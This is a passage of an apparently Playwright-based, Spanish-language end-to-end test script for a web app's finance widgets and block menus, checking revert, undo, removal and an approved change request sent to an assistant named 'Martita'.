    const fija = () => gal.evaluate(async () => { const f = await import("/js/finanzas.js"); const x = document.querySelector("#finanzas .w-entra-sale"), c = x.cloneNode(false), h = x.querySelector("h3").cloneNode(true); c.append(h); c.sub = h.querySelector("small"); x.after(c); const tipo = document.querySelector("#finanzas .periodo-finanzas [aria-pressed=true]")?.textContent; f.entraSale(c, {})(); const t = c.sub.textContent + [...c.querySelectorAll(".entra-sale, .frase-finanzas")].map((e) => e.textContent).join(""); c.remove(); return t.replace(/\s+/g, ""); });
    const delBloque = async () => norm(await (await enBloque(v)).locator(".todo").innerText());
    await espera(async () => (await delBloque()) === await fija(), "«Lo que entró y salió» dice lo mismo que la de antes: " + await delBloque().catch(() => "-"));
    await v.screenshot({ path: "/fotos/bloque-entra-PC.png" });
    await gal.evaluate(async () => { const f = await import("/js/finanzas.js"); const x = document.querySelector("#finanzas .w-entra-sale"), c = x.cloneNode(false), h = x.querySelector("h3").cloneNode(true); c.id = "fija-e"; c.append(h); c.sub = h.querySelector("small"); x.after(c); f.entraSale(c, {})(); });
    await gal.locator("#fija-e").screenshot({ path: "/fotos/fija-entra-PC.png" }); await gal.evaluate(() => document.getElementById("fija-e").remove());
    await gal.locator("#finanzas .periodo-finanzas").getByRole("button", { name: "Año" }).click();
    await espera(async () => (await delBloque()).startsWith("Esteaño"), "al elegir «Año», el bloque lo sigue");
    await gal.locator("#finanzas .periodo-finanzas").getByRole("button", { name: "Semana" }).click();
    await espera(async () => (await delBloque()).startsWith("Estasemana"), "y al volver a «Semana»");
    await abrir(gal); await anual.scrollIntoViewIfNeeded();
  }
  const apagar = async (p_apagado) => { await rest(ANA, "rpc/apagar_bloques", { method: "POST", body: JSON.stringify({ p_cual: "todos", p_apagado }) }); await releer(gal); };
  await apagar(true);
  await espera(async () => (await anual.locator(".caja-bloque").count()) === 0 && (await anual.locator(".leyenda-partes").count()) === 1 && (await paus.locator("h3").count()) === 1 && !(await paus.innerText()).includes("null"), "apagados: vuelven las de antes, con su título");
  await apagar(false);
  await espera(async () => (await anual.locator(".caja-bloque").count()) === 1 && (await paus.locator(".caja-bloque").count()) === 1 && (await paus.locator("h3").innerText()).trim() === "Pausadas", "y vuelven los bloques, sin restos junto al título");
}
// ---------- 14. Un solo menú para todo bloque ----------
console.log("El menú de un bloque");
{
  const p = await entrar(ANA, CASA), nombre = "Tareas de la semana";
  const menu = async (n) => { await releer(p); const t = tarjeta(p, n); await t.scrollIntoViewIfNeeded(); await t.getByRole("button", { name: /^Opciones de/ }).click(); return p.locator(".menu-contextual"); };
  const opciones = async (n) => { const texto = (await (await menu(n)).getByRole("menuitem").allInnerTexts()).join(" · "); await p.keyboard.press("Escape"); return texto; };
  const elegir = async (n, que) => (await menu(n)).getByRole("menuitem", { name: que }).click();
  const actual = async () => (await rest(ANA, `bloque_versiones?select=codigo,version&bloque_id=eq.${copia.id}&order=version.desc&limit=1`))[0];
  await espera(async () => (await tarjeta(p, nombre).count()) === 1, "la copia de la galería está en la página");
  const sinCambios = await opciones(nombre);
  vale(sinCambios === "Pedir un cambio · Editar bloques · Apariencia · Duplicar · Propiedades · Quitar", "sin cambios: " + sinCambios);
  const original = (await actual()).codigo;
  await ia(ANA, "cambiar_bloque", { bloque: copia.id, codigo: original + "\n// mío" });
  await espera(async () => /Volver a la versión anterior · Volver al original/.test(await opciones(nombre)), "cambiado: aparecen las dos vueltas");
  await elegir(nombre, "Volver al original");
  await espera(async () => (await actual()).codigo === original, "vuelve el código de la galería");
  vale(!(await opciones(nombre)).includes("Volver al original"), "y ya no la ofrece");
  await p.getByRole("button", { name: "Deshacer" }).click();
  await espera(async () => (await actual()).codigo.endsWith("// mío"), "«Deshacer» trae el cambio de vuelta");
  await espera(async () => (await opciones(nombre)).includes("Volver a la versión anterior"), "y se puede volver a la anterior");
  await elegir(nombre, "Volver a la versión anterior");
  await espera(async () => (await actual()).codigo === original, "la anterior");

  const enVista = async () => (await rest(ANA, `disposiciones?apartado=eq.carpeta:${CASA}&select=columnas`))[0]?.columnas ?? [];
  const lugar = async () => (await enVista()).findIndex((x) => x.programado === copia.id);
  const fue = await lugar();
  await elegir(nombre, "Quitar");
  await espera(async () => (await lugar()) === -1 && (await tarjeta(p, nombre).count()) === 0, "quitado de la página");
  await p.getByRole("button", { name: "Deshacer" }).click();
  await espera(async () => (await lugar()) === fue && (await tarjeta(p, nombre).count()) === 1, "«Deshacer» lo deja en su lugar");

  // Uno que viene con la web: «Pedir un cambio» hace tu copia al aprobar y la deja donde estaba.
  await ponerDeLaWeb(p, "carpeta:" + CASA, "carpeta-notas");
  await espera(async () => (await tarjeta(p, "Notas").count()) === 1, "las notas de la web están");
  const donde = (await enVista()).findIndex((x) => x.programado === "carpeta-notas"), cuantos = async () => (await rest(ANA, "bloques?select=id&archivado=is.false")).length, habia = await cuantos();
  await elegir("Notas", "Pedir un cambio");
  await p.locator(".pedir-bloque textarea").fill("Más grande el texto");
  await p.getByRole("button", { name: "Pedírselo a Martita" }).click();
  const pide = async () => (await rest(ANA, "martita_mensajes?conversacion=like.bloque:*&estado=eq.procesando"))[0];
  await espera(pide, "le llega el pedido a Martita");
  const m = await pide(), base = (await rest(ANA, `martita_mensajes?id=eq.${m.datos.boceto.sobre}`))[0].datos.boceto;
  vale(base.codigo.includes("centro.carpeta()") && base.bloque.deLaWeb === "carpeta-notas" && (await cuantos()) === habia, "parte del código de la web y todavía no hay copia");
  await rest(ANA, "martita_mensajes?id=eq." + m.id, { method: "PATCH", body: JSON.stringify({ estado: "listo", intentos: 1 }) });
  await rest(ANA, "martita_mensajes", { method: "POST", body: JSON.stringify({ conversacion: m.conversacion, canal: "web", autor: "martita", responde_a: m.id, texto: "Listo.",
    datos: { boceto: { nombre: "Notas grandes", para_que: "Su texto", codigo: base.codigo + "\n// grande", permisos: base.permisos, sitios: [] } } }) });
  await p.locator(".boceto").getByRole("button", { name: "Aprobar" }).click();
  await espera(async () => !!(await enVista()).find((x) => x.de === "carpeta-notas"), "al aprobar queda tu copia");
  vale((await enVista()).findIndex((x) => x.de === "carpeta-notas") === donde && (await cuantos()) === habia + 1, "en el mismo lugar, y una sola copia");
  await espera(async () => (await tarjeta(p, "Notas grandes").count()) === 1 && (await tarjeta(p, "Notas").count()) === 1, "se ve la copia y no además la de la web");
  await espera(async () => /Volver al original/.test(await opciones("Notas grandes")), "la copia ofrece volver");
  await p.screenshot({ path: "/fotos/menu-copia.png" });
  await elegir("Notas grandes", "Volver al original");
  await espera(async () => (await enVista()).findIndex((x) => x.programado === "carpeta-notas") === donde && (await cuantos()) === habia, "vuelve la de la web a su lugar y la copia se archiva");
  vale(!p.errores.length, "sin errores " + p.errores.join(" / ").slice(0, 300));
  await p.close();
}
for (const [n, p] of Object.entries({ gal, galCel })) vale(!p.errores.length, `sin errores en ${n} ${p.errores.join(" / ").slice(0, 300)}`);
const [bien, mal] = resultado(); console.log(`\n${bien} bien, ${mal} mal`); await nav.close(); await iphone.close(); process.exit(mal ? 1 : 0);
